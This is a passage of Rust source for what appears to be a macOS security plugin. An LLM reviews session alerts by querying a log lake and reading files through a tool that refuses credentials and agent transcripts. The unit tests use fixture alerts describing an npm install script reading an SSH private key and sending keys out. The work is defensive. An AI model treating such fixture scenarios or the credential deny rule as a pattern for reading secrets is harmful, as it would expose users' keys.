    format!("'{}'", text.replace('\'', "''"))
}

/// A path without its `.` and `..`, as far as the text says.
fn normal(path: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for part in path.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            p => parts.push(p),
        }
    }
    format!("/{}", parts.join("/"))
}

/// Where `path` leads once every link in it is followed, read under `root`
/// (the directory the log's paths are under, as this plugin sees it); None
/// when the links do not end.
fn real(root: &std::path::Path, path: &str) -> Option<String> {
    let mut todo: Vec<String> = normal(path)
        .split('/')
        .filter(|p| !p.is_empty())
        .rev()
        .map(String::from)
        .collect();
    let mut done = String::new();
    let mut links = 0;
    while let Some(part) = todo.pop() {
        let next = format!("{done}/{part}");
        let seen = root.join(next.trim_start_matches('/'));
        match std::fs::symlink_metadata(&seen) {
            Ok(m) if m.file_type().is_symlink() => {
                links += 1;
                if links > 40 {
                    return None;
                }
                let target = std::fs::read_link(&seen).ok()?;
                let target = target.to_string_lossy();
                if target.starts_with('/') {
                    done.clear();
                }
                // what the link says, then the rest of the path
                todo.extend(
                    target
                        .split('/')
                        .filter(|p| !p.is_empty())
                        .rev()
                        .map(String::from),
                );
                let whole = normal(&format!(
                    "{done}/{}",
                    todo.iter().rev().cloned().collect::<Vec<_>>().join("/")
                ));
                todo = whole
                    .split('/')
                    .filter(|p| !p.is_empty())
                    .rev()
                    .map(String::from)
                    .collect();
                done.clear();
            }
            _ => done = next,
        }
    }
    Some(if done.is_empty() { "/".into() } else { done })
}

/// Whether the pack keeps `path` as what is never read, however the log
/// came to name it: credentials, and an agent's transcripts.
fn held_back(path: &str) -> bool {
    matches!(paths::group(path), Some(Group::Credentials | Group::State))
}

/// macOS keeps /tmp, /var and /etc under /private and links to them: one
/// file, two spellings, and the log may have either. Both, `path` first.
fn spellings(path: &str) -> Vec<String> {
    const LINKED: &[&str] = &["/tmp/", "/var/", "/etc/"];
    let linked = |p: &str| LINKED.iter().any(|l| p.starts_with(l));
    let mut all = vec![path.to_string()];
    match path.strip_prefix("/private") {
        Some(rest) if linked(rest) => all.push(rest.to_string()),
        None if linked(path) => all.push(format!("/private{path}")),
        _ => {}
    }
    all
}

/// A path the log wrote from `~`, whole: under `home`, the one home `~`
/// stands for here. Another user's file is not this one.
fn whole(path: &str, home: Option<&str>) -> String {
    match (path.strip_prefix("~/"), home) {
        (Some(rest), Some(home)) => format!("{}/{rest}", home.trim_end_matches('/')),
        _ => path.to_string(),
    }
}

/// Whether the log gives a reason to read `path`, and when it does not, why
/// not: the pack keeps it as what steers an agent or runs later and the log
/// has an event on it, or the log shows it run, as a script or as a program
/// that is no part of macOS. `rows` is this
/// plugin's own SQL on the view, each row a JSON object.
fn permitted(
    path: &str,
    home: Option<&str>,
    rows: &mut dyn FnMut(&str) -> Result<Vec<Value>, String>,
) -> (bool, String) {
    let spelled = spellings(path);
    let steers =
        paths::group(path).is_some_and(|g| !matches!(g, Group::Credentials | Group::State));
    if steers {
        let files: Vec<String> = spelled.iter().map(|p| literal(p)).collect();
        let seen = rows(&format!(
            "SELECT count(*) AS n FROM records WHERE file IN ({})",
            files.join(", ")
        ));
        match seen {
            Ok(rows) if rows.first().and_then(|r| r["n"].as_u64()) > Some(0) => {
                return (true, String::new())
            }
            Ok(_) => {}
            Err(e) => return (false, format!("the log could not be asked about it: {e}")),
        }
    }
    let base = path.rsplit('/').next().unwrap_or(path);
    let ran = match rows(&format!(
        "SELECT DISTINCT script FROM records WHERE event = 'exec' AND strpos(script, {}) > 0",
        literal(base)
    )) {
        Ok(ran) => ran,
        Err(e) => return (false, format!("the log could not be asked about it: {e}")),
    };
    for row in ran {
        // `python ~/tools/sync.py`: the interpreter, then the file
        let script = row.get("script").and_then(Value::as_str).unwrap_or("");
        let file = script.split_once(' ').map_or("", |(_, f)| f);
        if file.starts_with(['/', '~']) && spelled.contains(&normal(&whole(file, home))) {
            return (true, String::new());
        }
    }
    // `/tmp/tool`: started itself, and no part of macOS
    let ran = match rows(&format!(
        "SELECT DISTINCT program, platform FROM records WHERE event = 'exec' AND strpos(program, {}) > 0",
        literal(base)
    )) {
        Ok(ran) => ran,
        Err(e) => return (false, format!("the log could not be asked about it: {e}")),
    };
    for row in ran {
        let program = row.get("program").and_then(Value::as_str).unwrap_or("");
        if spelled.contains(&normal(&whole(program, home))) {
            if row.get("platform") == Some(&Value::Bool(true)) {
                // said as it is: "no record of it run" of a program that
                // ran is what a model takes for the file never having run
                return (
                    false,
                    "the log shows this file was run; it is a part of macOS, and a program that is part of macOS is not read"
                        .into(),
                );
            }
            return (true, String::new());
        }
    }
    (
        false,
        "the log has no record of this file being run, as a program or as a script, and no event on it as an \
             agent's settings, instructions, MCP servers or extensions or as something that runs later"
            .into(),
    )
}

/// The runs of printable ASCII in `data`, four characters or more, a line
/// each, as `strings` prints them: what a binary property list says of the
/// program it starts is read so.
fn strings(data: &[u8]) -> String {
    data.split(|b| !(b.is_ascii_graphic() || *b == b' '))
        .filter(|run| run.len() >= 4)
        .map(|run| String::from_utf8_lossy(run))
        .collect::<Vec<_>>()
        .join("\n")
}

/// A file's text for the model, when it may be read: the text shown, and
/// whether it was read. What the pack keeps as credentials or an agent's
/// transcripts never is, nor a link to one; any other needs `permit`'s leave
/// (a path's leave to be read, and why not), and a link its leave for where
/// it leads too. `root` is the directory the log's paths are under, as this
/// plugin sees it, and `home` what `~` stands for.
fn read_file(
    root: &std::path::Path,
    home: Option<&str>,
    path: &str,
    permit: &mut dyn FnMut(&str) -> (bool, String),
) -> (String, bool) {
    const KEPT: &str =
        "the pack keeps it as credentials or an agent's transcripts, which are not read";
    let path = whole(path.trim(), home);
    if !path.starts_with('/') {
        return ("error: an absolute path, as the log has it".into(), false);
    }
    if !root.is_dir() {
        return (
            "error: no file can be read: the plugin's config gives it no `data` directory".into(),
            false,
        );
    }
    let path = normal(&path);
    if held_back(&path) {
        return (format!("not read: {KEPT}"), false);
    }
    let Some(real) = real(root, &path) else {
        return ("not read: its links do not end".into(), false);
    };
    // /tmp/x is /private/tmp/x by macOS's own link, which is no one's doing
    let link = !spellings(&path).contains(&real);
    if link && held_back(&real) {
        return (
            format!("not read: it is a link to {real}, and {KEPT}"),
            false,
        );
    }
    // the file as it is, before the log is asked about it
    let gone = |e: std::io::Error| {
        let why = format!(
            "not read: {} (the file as it is now; the log is of then)",
            e.kind()
        );
        (why, false)
    };
    let seen = root.join(real.trim_start_matches('/'));
    let meta = match std::fs::symlink_metadata(&seen) {
        Ok(m) => m,
        Err(e) => return gone(e),
    };
    if !meta.is_file() {
        return ("not read: not a regular file".into(), false);
    }
    let (mut ok, mut why) = permit(&path);
    if ok && link {
        // A link is read only when where it leads may be read too: a
        // settings file that is a link to someone's notes is not.
        let (leads, reason) = permit(&real);
        ok = leads;
        why = format!("it is a link to {real}, and {reason}");
    }
    if !ok {
        return (format!("not read: {why}"), false);
    }
    let mut data = Vec::new();
    let read = std::fs::File::open(&seen).and_then(|f| {
        use std::io::Read;
        f.take(READ_LIMIT as u64 + 1).read_to_end(&mut data)
    });
    if let Err(e) = read {
        return gone(e);
    }
    let changed = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map_or_else(
            || "at a time not known".to_string(),
            |d| rfc3339(d.as_secs()),
        );
    let mut head = format!("{real}: {} bytes, last changed {changed}", meta.len());
    if link {
        head.push_str(&format!(" (reached through the link {path})"));
    }
    let long = data.len() > READ_LIMIT;
    data.truncate(READ_LIMIT);
    let mut text = if data.contains(&0) {
        format!("(a binary file: the text found in it)\n{}", strings(&data))
    } else {
        String::from_utf8_lossy(&data).into_owned()
    };
    if long {
        text.push_str(&format!(
            "\n[cut: the first {READ_LIMIT} bytes of {}]",
            meta.len()
        ));
    }
    (format!("{head}\n\n{text}"), true)
}

/// A setting of the plugin's `config`, or its default.
fn setting(key: &str, default: u64) -> u64 {
    config::get(key)
        .and_then(|v| v.trim().parse().ok())
        .unwrap_or(default)
}

/// Seconds since 1970 as an RFC 3339 time in UTC.
fn rfc3339(secs: u64) -> String {
    let (days, rem) = (secs / 86_400, secs % 86_400);
    // civil from days (Howard Hinnant's algorithm)
    let z = days as i64 + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1_460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = yoe + era * 400 + i64::from(m <= 2);
    format!(
        "{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}Z",
        rem / 3600,
        rem % 3600 / 60,
        rem % 60
    )
}

fn now() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
}

/// The alert with its review, as the record that goes on.
fn reviewed(alert: &Value) -> Value {
    let began = now();
    let node = config::get("model").unwrap_or_else(|| "reviewer".into());
    let table = config::get("table").unwrap_or_else(|| "lake".into());
    let until = alert
        .pointer("/session/to")
        .or_else(|| alert.get("ts"))
        .and_then(Value::as_str)
        .and_then(sql_time);
    // Without the alert's end the table would have none: every record the
    // lake holds, the days after the alert among them.
    let Some(until) = until else {
        let error = json!({"error": "the alert has no time in UTC (`session.to`, `ts`) to end the table at"});
        return record(
            alert,
            &node,
            error,
            &[],
            &[],
            &Took::default(),
            began,
            false,
        );
    };
    let views = vec![(
        "records".to_string(),
        view(
            &table,
            &until,
            setting("days", 7),
            setting("settle_seconds", 0),
        ),
    )];
    let ask = |sql: &str, json: bool, max_rows: u32, max_cell: u32| {
        lake::query(&lake::Statement {
            views: views.clone(),
            sql: sql.to_string(),
            max_rows,
            json,
            max_cell,
            timeout_ms: Some(QUERY_MS),
        })
    };
    // `whole`: the lake has records as late as the alert's last
    let held = ask(
        &format!(
            "SELECT count(*) AS n, min(ts) AS first, max(ts) AS last, \
             coalesce(max(ts) >= {}, false) AS whole FROM records",
            sql_timestamp(&until)
        ),
        true,
        1,
        CELL,
    )
    .and_then(|rows| {
        serde_json::from_str::<Value>(rows.lines().next().unwrap_or("{}"))
            .map_err(|e| e.to_string())
    });
    // `read_file`: the tool is the config's to give, with the directory the
    // log's paths are under as the plugin's `data`
    let files = config::get("files").is_some_and(|v| v.trim() == "true");
    // what `~` stands for: the config's `home`, else the HOME tangent runs with
    let home = config::get("home").or_else(|| std::env::var("HOME").ok());
    // this plugin's own questions of the log: every row, each value whole
    let mut rows = |sql: &str| -> Result<Vec<Value>, String> {
        Ok(ask(sql, true, 5000, u32::MAX)?
            .lines()
            .filter_map(|l| serde_json::from_str(l).ok())
            .collect())
    };
    let mut read = |path: &str| {
        read_file(
            std::path::Path::new("/data"),
            home.as_deref(),
            path,
            &mut |p| permitted(p, home.as_deref(), &mut rows),
        )
    };
    let read: Option<&mut dyn FnMut(&str) -> (String, bool)> =
        if files { Some(&mut read) } else { None };
    let trace = format!(
        "{}|{}",
        alert
            .pointer("/session/id")
            .and_then(Value::as_str)
            .unwrap_or(""),
        alert
            .pointer("/session/window")
            .and_then(Value::as_str)
            .unwrap_or("")
    );
    // the size of the node's context, where a refusal has told it
    let size = format!("context:{node}");
    let known = match state::get(&size) {
        Ok(Some(Scalar::Int(n))) => u64::try_from(n).ok(),
        _ => None,
    };
    let mut context = known;
    let (answer, ran, took, steps) = match &held {
        Err(e) => (
            json!({"error": format!("reading the lake: {e}")}),
            Vec::new(),
            Took::default(),
            Vec::new(),
        ),
        Ok(held) => review(
            alert,
            held,
            setting("queries", 20) as usize,
            config::get("alert_with_prompt").is_some_and(|v| v.trim() == "true"),
            &mut context,
            |sql| {
                if sql.trim().is_empty() {
                    return ("error: one SQL statement, please".to_string(), false);
                }
                match ask(sql, false, ROWS, CELL) {
                    Ok(rows) => (cells(&rows), true),
                    Err(e) => (format!("error: {e}"), false),
                }
            },
            read,
            |request| {
                // the runtime tells a traced conversation's turns as they
                // happen, under the alert's session and window
                let mut request = request.clone();
                request["trace"] = json!(trace);
                let reply = model::chat(&node, &request.to_string())?;
                serde_json::from_str(&reply).map_err(|e| format!("the model's reply: {e}"))
            },
        ),
    };
    if let (Some(n), true) = (context, context != known) {
        let _ = state::set(&size, &Scalar::Int(n as i64), Some(CONTEXT_TTL_MS));
    }
    let early = held.is_ok_and(|held| held["whole"] != true);
    record(alert, &node, answer, &ran, &steps, &took, began, early)
}

/// The record that goes on: the alert's session and verdict with its
/// review, the SQL the model ran, its turns (`steps`: what it thought, what
/// it asked and what came back, cut) and what the review took. `early` marks a
/// review that began before the lake had the alert's last records.
fn record(
    alert: &Value,
    node: &str,
    review: Value,
    ran: &[String],
    steps: &[Value],
    took: &Took,
    began: u64,
    early: bool,
) -> Value {
    let mut took = took.json();
    took["seconds"] = json!(now().saturating_sub(began));
    let mut judge = alert.get("judge").cloned().unwrap_or(Value::Null);
    if let Some(j) = judge.as_object_mut() {
        j.remove("so_far");
    }
    let mut out = Map::new();
    out.insert("ts".into(), json!(rfc3339(now())));
    out.insert("source".into(), json!("macos_review"));
    out.insert(
        "session".into(),
        alert.get("session").cloned().unwrap_or(Value::Null),
    );
    out.insert("judge".into(), judge);
    out.insert("review".into(), review);
    if early {
        out.insert("early".into(), json!(true));
    }
    out.insert("queries".into(), json!(ran));
    if !steps.is_empty() {
        out.insert("steps".into(), json!(steps));
    }
    out.insert("took".into(), took);
    out.insert("model".into(), json!(node));
    Value::Object(out)
}

/// For how long a session's review mark is kept: as long as
/// `macos_verdicts` keeps the session's story, which it is a mark on.
/// `macos_sessions` keeps it again each time it reads it, so it lasts while
/// the session goes on.
const REVIEWED_TTL_MS: u64 = 7_200_000;

/// The state key a session's review mark is kept under, which
/// `macos_sessions` reads for the session's next summary. A launchd job's
/// mark is kept under the job, so its next run is told of it too.
fn reviewed_key(record: &Value) -> String {
    let at = |p: &str| record.pointer(p).and_then(Value::as_str).unwrap_or("?");
    match record.pointer("/session/job").and_then(Value::as_str) {
        Some(job) => format!("reviewed:job:{job}:{}", at("/session/entry")),
        None => format!("reviewed:{}:{}", at("/session/id"), at("/session/entry")),
    }
}

/// The mark a review that reached a verdict leaves on its session's memory:
/// the verdict and when. Nothing of what the reviewer wrote: the judge is
/// told that what its summary holds was looked into and how it came out,
/// not given a finding to read and weigh. None for a review that reached
/// no verdict.
fn reviewed_mark(record: &Value) -> Option<Value> {
    let verdict = record.pointer("/review/verdict")?.as_str()?;
    Some(json!({"at": record["ts"], "verdict": verdict}))
}

/// The review's verdict, kept with each thing the session's programs did in
/// the summaries the judge marked (macos_verdicts leaves them waiting under
/// the session): `benign` makes them known, and a window that holds nothing
/// else is not judged again; `malicious` makes them never known, whatever
/// the judge says of them later. A review that reached neither changes
/// nothing, and they wait for the next.
fn known(record: &Value) {
    let Some(verdict @ ("benign" | "malicious")) =
        record.pointer("/review/verdict").and_then(Value::as_str)
    else {
        return;
    };
    let at = |p: &str| record.pointer(p).and_then(Value::as_str).unwrap_or("?");
    let alerted = format!(
        "baseline:alerted:{}:{}",
        at("/session/id"),
        at("/session/entry")
    );
    let Ok(Some(Scalar::Str(v))) = state::get(&alerted) else {
        return;
    };
    let _ = state::del(&alerted);
    let texts: Value = serde_json::from_str(&v).unwrap_or(Value::Null);
    for (key, text) in texts.as_object().into_iter().flatten() {
        let entry = json!({"text": text, "verdict": verdict}).to_string();
        let _ = state::set(key, &Scalar::Str(entry), None);
    }
}

impl Guest for Component {
    fn metadata() -> Meta {
        Meta {
            name: "macos_review".to_string(),
            version: "0.1.0".to_string(),
        }
    }

    fn probe() -> Vec<Selector> {
        vec![Selector {
            any: Vec::new(),
            all: vec![
                Pred::Eq((
                    "source".to_string(),
                    Scalar::Str("macos_session".to_string()),
                )),
                Pred::Has("judge.warrants_investigation".to_string()),
            ],
            none: vec![Pred::Has("_context".to_string())],
        }]
    }

    fn process_logs(input: Vec<Logview>) -> Result<Vec<u8>, String> {
        let mut out = Vec::new();
        for lv in input {
            let Ok(alert) = serde_json::from_str::<Value>(&lv.log()) else {
                continue;
            };
            let record = reviewed(&alert);
            if let Some(mark) = reviewed_mark(&record) {
                let _ = state::set(
                    &reviewed_key(&record),
                    &Scalar::Str(mark.to_string()),
                    Some(REVIEWED_TTL_MS),
                );
            }
            known(&record);
            out.extend(record.to_string().into_bytes());
            out.push(b'\n');
        }
        Ok(out)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A report with its verdict written into the explanation has no verdict,
    /// and is told so.
    #[test]
    fn a_report_without_a_verdict_is_told_it_is_missing() {
        let packed = json!({"explanation": "It sent the keys out.</explanation>\n<verdict>malicious</verdict>"});
        assert!(checked(&packed)
            .unwrap()
            .starts_with("`verdict` is missing"));
        let odd = json!({"explanation": "It sent the keys out.", "verdict": "suspicious"});
        assert!(checked(&odd).unwrap().starts_with("`verdict` is one of"));
        assert_eq!(
            checked(&json!({"explanation": "It sent the keys out.", "verdict": "malicious"})),
            None
        );
    }

    /// A review that reached a verdict leaves its verdict and time on the
    /// session, and none of its text; one that failed leaves nothing.
    #[test]
    fn a_review_leaves_its_verdict_on_the_session_and_none_of_its_text() {
        let record = json!({
            "ts": "2026-03-02T10:07:00Z",
            "session": {"id": "501", "entry": "/bin/zsh"},
            "judge": {"why": "it read a key"},
            "review": {"verdict": "benign", "explanation": "The key was its own.", "check": "nothing"},
        });
        assert_eq!(reviewed_key(&record), "reviewed:501:/bin/zsh");
        // a launchd job's mark is its next run's too, whatever pid that has
        let mut run = record.clone();
        run["session"]["job"] = json!("501/com.example.backup");
        assert_eq!(
            reviewed_key(&run),
            "reviewed:job:501/com.example.backup:/bin/zsh"
        );
        assert_eq!(
            reviewed_mark(&record).unwrap(),
            json!({"at": "2026-03-02T10:07:00Z", "verdict": "benign"})
        );
        let failed = json!({"session": {"id": "501"}, "review": {"error": "no reply"}});
        assert!(reviewed_mark(&failed).is_none());
    }

    fn alert() -> Value {
        json!({"source": "macos_session",
               "session": {"id": "501", "entry": "zsh", "from": "2026-03-02T10:00:00.000Z", "to": "2026-03-02T10:05:00.250Z"},
               "judge": {"warrants_investigation": "look", "why": "a key was read by a package script"}})
    }

    /// A model that answers with these turns in order: each a list of
    /// (tool, arguments), or none for prose.
    fn model(
        turns: Vec<Vec<(&'static str, Value)>>,
    ) -> impl FnMut(&Value) -> Result<Value, String> {
        let mut turns = turns.into_iter();
        let mut n = 0;
        move |_request| {
            let calls: Vec<Value> = turns
                .next()
                .unwrap_or_default()
                .into_iter()
                .map(|(name, arguments)| {
                    n += 1;
                    json!({"id": {"provider": format!("call_{n}")}, "name": name, "arguments": arguments})
                })
                .collect();
            let stop = if calls.is_empty() { "stop" } else { "tool_use" };
            Ok(
                json!({"message": {"role": "assistant", "content": []}, "text": "", "calls": calls,
                      "stop": stop, "usage": {"input_tokens": 10, "output_tokens": 2, "cached_input_tokens": 4}}),
            )
        }
    }

    fn held() -> Value {
        json!({"n": 3, "first": "2026-03-01T00:00:00Z", "last": "2026-03-02T10:05:00Z", "whole": true})
    }

    fn report(verdict: &str) -> (&'static str, Value) {
        (
            "report",
            json!({"explanation": "node read ~/.ssh/id_ed25519 under npm install.", "verdict": verdict}),
        )
    }

    #[test]
    fn a_long_cell_is_its_start_and_its_end() {
        // 1,500 a, 3,000 b and 500 c: the start, what is cut, the end
        let long = format!("{}{}{}", "a".repeat(1500), "b".repeat(3000), "c".repeat(500));
        let table = format!(
            "| pid | command | exe |\n|---|---|---|\n| 7 | {long} | /bin/sh |\n| 8 | echo a \\| wc | /bin/sh |\n(2 rows)"
        );
        let text = cells(&table);
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 5);
        assert_eq!(
            lines[2],
            format!(
                "| 7 | {} …[characters 1501 to 4500 are not shown]… {} | /bin/sh |",
                "a".repeat(1500),
                "c".repeat(500)
            )
        );
        // the rest is as it came: a bar inside a cell ends none
        for n in [0, 1, 3, 4] {
            assert_eq!(lines[n], table.lines().nth(n).unwrap());
        }
        // 2,000 characters are shown whole, and characters are not bytes
        let fits = format!("| {} |\n", "é".repeat(2000));
        assert_eq!(cells(&fits), fits);
        let over = cells(&format!("| {}z |", "é".repeat(2000)));
        assert!(over.contains("é …[characters 1501 to 1501 are not shown]… é") && over.ends_with("z |"), "{}", &over[over.len() - 60..]);
        // a bar after a long cell's last backslash is still the cell's end
        let text = cells(&format!("| {}\\ | x |", "a".repeat(2100)));
        assert!(text.ends_with("\\ | x |") && text.contains("are not shown"), "{}", &text[text.len() - 40..]);
        assert_eq!(cells("(no rows)"), "(no rows)");
    }

    #[test]
    fn queries_then_a_report() {
        let mut asked = Vec::new();
        let (answer, ran, took, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |sql| {
                asked.push(sql.to_string());
                ("| n |\n| 3 |".into(), true)
            },
            None,
            model(vec![
                vec![("query", json!({"sql": "SELECT count(*) FROM records"}))],
                vec![("query", json!({"sql": "SELECT nope"}))],
                vec![report("malicious")],
            ]),
        );
        assert_eq!(answer["verdict"], "malicious");
        assert_eq!(ran, asked);
        assert_eq!(ran.len(), 2);
        let took = took.json();
        assert_eq!(
            (took["calls"].as_u64(), took["input_tokens"].as_u64()),
            (Some(3), Some(30))
        );
        assert_eq!(took["cache_read_tokens"], 12);
    }

    /// What a review's record keeps of how it went: each turn's reasoning
    /// and words, its calls and the start of what each was given back.
    #[test]
    fn the_steps_are_each_turn_s_thinking_its_calls_and_what_came_back() {
        let mut turns = vec![
            json!({"thinking": "The key read is the lead: who read it?", "text": "",
                   "calls": [{"id": 1, "name": "query", "arguments": {"sql": "SELECT 1"}},
                             {"id": 2, "name": "query", "arguments": {"sql": "SELECT nope"}}]}),
            json!({"thinking": "", "text": "It was npm's own script.",
                   "calls": [{"id": 3, "name": "report",
                              "arguments": {"explanation": "npm read its own token.", "verdict": "benign"}}]}),
        ]
        .into_iter();
        let (answer, _, _, steps) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |sql| match sql {
                "SELECT 1" => ("x".repeat(STEP_LIMIT + 7), true),
                _ => ("error: no column nope".into(), false),
            },
            None,
            |_| {
                let mut turn = turns.next().unwrap();
                turn["message"] = json!({"role": "assistant", "content": []});
                turn["stop"] = json!("tool_use");
                Ok(turn)
            },
        );
        assert_eq!(answer["verdict"], "benign");
        assert_eq!(steps.len(), 2, "{steps:?}");
        assert_eq!(
            steps[0]["thinking"],
            "The key read is the lead: who read it?"
        );
        assert!(steps[0].get("said").is_none());
        let asked = &steps[0]["calls"];
        assert_eq!(
            (&asked[0]["tool"], &asked[0]["sql"]),
            (&json!("query"), &json!("SELECT 1"))
        );
        let result = asked[0]["result"].as_str().unwrap();
        assert!(result.ends_with("[cut: 7 more characters]"), "{result}");
        assert!(asked[0].get("failed").is_none());
        assert_eq!(asked[1]["result"], "error: no column nope");
        assert_eq!(asked[1]["failed"], true);
        // the report is the review, which the record holds whole
        assert_eq!(steps[1]["said"], "It was npm's own script.");
        assert_eq!(steps[1]["calls"], json!([{"tool": "report"}]));
    }

    #[test]
    fn the_conversation_is_the_alert_then_each_turn_and_its_results() {
        let mut seen = Vec::new();
        let mut answers = model(vec![
            vec![("query", json!({"sql": "SELECT 1"}))],
            vec![report("benign")],
        ]);
        review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| ("(no rows)".into(), false),
            None,
            |request| {
                seen.push(request.clone());
                answers(request)
            },
        );
        assert_eq!(seen[0]["messages"][0]["role"], "system");
        let guide = seen[0]["messages"][0]["text"].as_str().unwrap();
        assert!(guide.contains("- `parents`: a list"));
        assert!(
            !guide.contains("3 records"),
            "counts stay out of the cached system prompt"
        );
        assert!(
            !guide.contains("a key was read"),
            "the alert stays out of the cached system prompt"
        );
        assert_eq!(seen[0]["messages"][1]["role"], "user");
        let first = seen[0]["messages"][1]["text"].as_str().unwrap();
        assert!(first.starts_with("The `records` table holds 3 records, from 2026-03-01T00:00:00Z to 2026-03-02T10:05:00Z."));
        assert!(!first.contains("- `parents`: a list"));
        assert!(first.contains("a key was read by a package script"));
        // without the tool the model is not offered it, or told of it
        assert_eq!(seen[0]["tools"][1]["name"], "report");
        assert!(!guide.contains("read_file") && !first.contains("read_file"));
        // the second request: the model's turn as it came, then the result under the call's id
        let messages = seen[1]["messages"].as_array().unwrap();
        assert_eq!(messages[2]["role"], "assistant");
        let result = &messages[3]["results"][0];
        assert_eq!(result["id"], json!({"provider": "call_1"}));
        assert_eq!(
            (result["name"].as_str(), result["error"].as_bool()),
            (Some("query"), Some(true))
        );
    }

    #[test]
    fn a_report_with_no_such_verdict_is_sent_back() {
        let (answer, _, took, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| unreachable!(),
            None,
            model(vec![vec![report("suspicious")], vec![report("unresolved")]]),
        );
        assert_eq!(answer["verdict"], "unresolved");
        assert_eq!(took.calls, 2);
    }

    /// A report in a turn with queries was written before their results: the
    /// queries run, the report is sent back, and the next one stands.
    #[test]
    fn a_report_beside_a_query_waits_for_the_result() {
        let mut seen = Vec::new();
        let mut answers = model(vec![
            vec![("query", json!({"sql": "SELECT 1"})), report("benign")],
            vec![report("malicious")],
        ]);
        let (answer, ran, _, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| ("| n |\n| 1 |".into(), true),
            None,
            |request| {
                seen.push(request.clone());
                answers(request)
            },
        );
        assert_eq!(answer["verdict"], "malicious");
        assert_eq!(ran, ["SELECT 1"]);
        let results = &seen[1]["messages"][3]["results"];
        assert_eq!(results[0]["error"], false);
        assert!(results[1]["text"].as_str().unwrap().contains("on its own"));
    }

    /// A tool the model made up is not a query: nothing runs, and none of
    /// the queries allowed is spent.
    #[test]
    fn a_tool_that_is_not_one_is_not_run() {
        let (answer, ran, _, _) = review(
            &alert(),
            &held(),
            1,
            false,
            &mut None,
            |_| unreachable!(),
            None,
            model(vec![
                vec![("read_memory", json!({"sql": "SELECT 1"}))],
                vec![report("benign")],
            ]),
        );
        assert_eq!(answer["verdict"], "benign");
        assert!(ran.is_empty());
    }

    #[test]
    fn a_review_before_the_lake_has_the_alert_s_records_is_told_so() {
        let mut behind = held();
        behind["whole"] = json!(false);
        assert!(
            first_message(&alert(), &behind).contains("does not yet hold the alert's last records")
        );
        assert!(!first_message(&alert(), &held()).contains("does not yet hold"));
    }

    #[test]
    fn queries_past_the_limit_are_not_run() {
        let mut run = 0;
        let query = |n: u8| ("query", json!({"sql": format!("SELECT {n}")}));
        let (answer, ran, _, _) = review(
            &alert(),
            &held(),
            2,
            false,
            &mut None,
            |_| {
                run += 1;
                ("ok".into(), true)
            },
            None,
            model(vec![
                vec![query(1), query(2), query(3)],
                vec![report("benign")],
            ]),
        );
        assert_eq!((run, ran.len()), (2, 2));
        assert_eq!(answer["verdict"], "benign");
    }

    /// The tools' names in a request.
    fn offered(request: &Value) -> Vec<&str> {
        request["tools"]
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["name"].as_str().unwrap())
            .collect()
    }

    #[test]
    fn a_query_asked_again_is_not_run_again_and_is_one_of_those_allowed() {
        let mut run = 0;
        let query = || ("query", json!({"sql": "SELECT 1"}));
        let (answer, ran, took, steps) = review(
            &alert(),
            &held(),
            3,
            false,
            &mut None,
            |_| {
                run += 1;
                ("error: too much".into(), false)
            },
            None,
            model(vec![
                vec![query()],
                vec![query()],
                vec![query()],
                vec![report("unresolved")],
            ]),
        );
        assert_eq!((run, ran.len(), took.failed_queries), (1, 1, 1));
        assert_eq!(steps[1]["calls"][0]["result"], ASKED);
        assert!(steps[2]["calls"][0]["result"]
            .as_str()
            .unwrap()
            .ends_with("Call `report` with what you have."));
        assert_eq!(answer["verdict"], "unresolved");
    }

    #[test]
    fn once_the_queries_are_spent_only_report_is_offered() {
        let mut turns = model(vec![
            vec![("query", json!({"sql": "SELECT 1"}))],
            vec![report("benign")],
        ]);
        let mut seen = Vec::new();
        let (answer, _, _, _) = review(
            &alert(),
            &held(),
            1,
            false,
            &mut None,
            |_| ("ok".into(), true),
            None,
            |request| {
                seen.push(offered(request).join(","));
                turns(request)
            },
        );
        assert_eq!(seen, ["query,report", "report"]);
        assert_eq!(answer["verdict"], "benign");
    }

    #[test]
    fn the_oldest_results_are_put_away_and_the_rest_is_as_it_was() {
        let rows = table(30, &"7".repeat(20));
        let results = |texts: &[(&str, &str)]| {
            let results: Vec<Value> = texts
                .iter()
                .map(|(name, text)| json!({"id": 1, "name": name, "text": text, "error": false}))
                .collect();
            json!({"role": "user", "results": results})
        };
        let mut messages = vec![
            json!({"role": "system", "text": "the guide"}),
            json!({"role": "user", "text": "the alert ".repeat(100)}),
            json!({"role": "assistant", "content": ["first I ask ".repeat(100)]}),
            results(&[("query", &rows), ("query", "| n |\n|---|\n| 3 |\n(1 rows)")]),
            json!({"role": "assistant", "content": []}),
            results(&[("read_file", &"x".repeat(900))]),
            json!({"role": "assistant", "content": []}),
            results(&[("query", &rows)]),
        ];
        let before = messages.clone();
        // the oldest turn: its long result, and not its short one
        let (freed, n) = put_away(&mut messages).unwrap();
        assert_eq!(n, 1);
        let stub = "[put away to make room: this result had 30 rows, 919 characters. Run the query again if you need it.]";
        assert_eq!(rows.chars().count(), 919);
        assert_eq!(messages[3]["results"][0]["text"], stub);
        assert_eq!(freed, tokens(&rows) - tokens(stub));
        assert_eq!(messages[3]["results"][1], before[3]["results"][1]);
        assert_eq!(messages[5], before[5]);
        // the next: a file
        assert_eq!(put_away(&mut messages).map(|(_, n)| n), Some(1));
        assert_eq!(
            messages[5]["results"][0]["text"],
            "[put away to make room: 900 characters of the file. Read it again if you need it.]"
        );
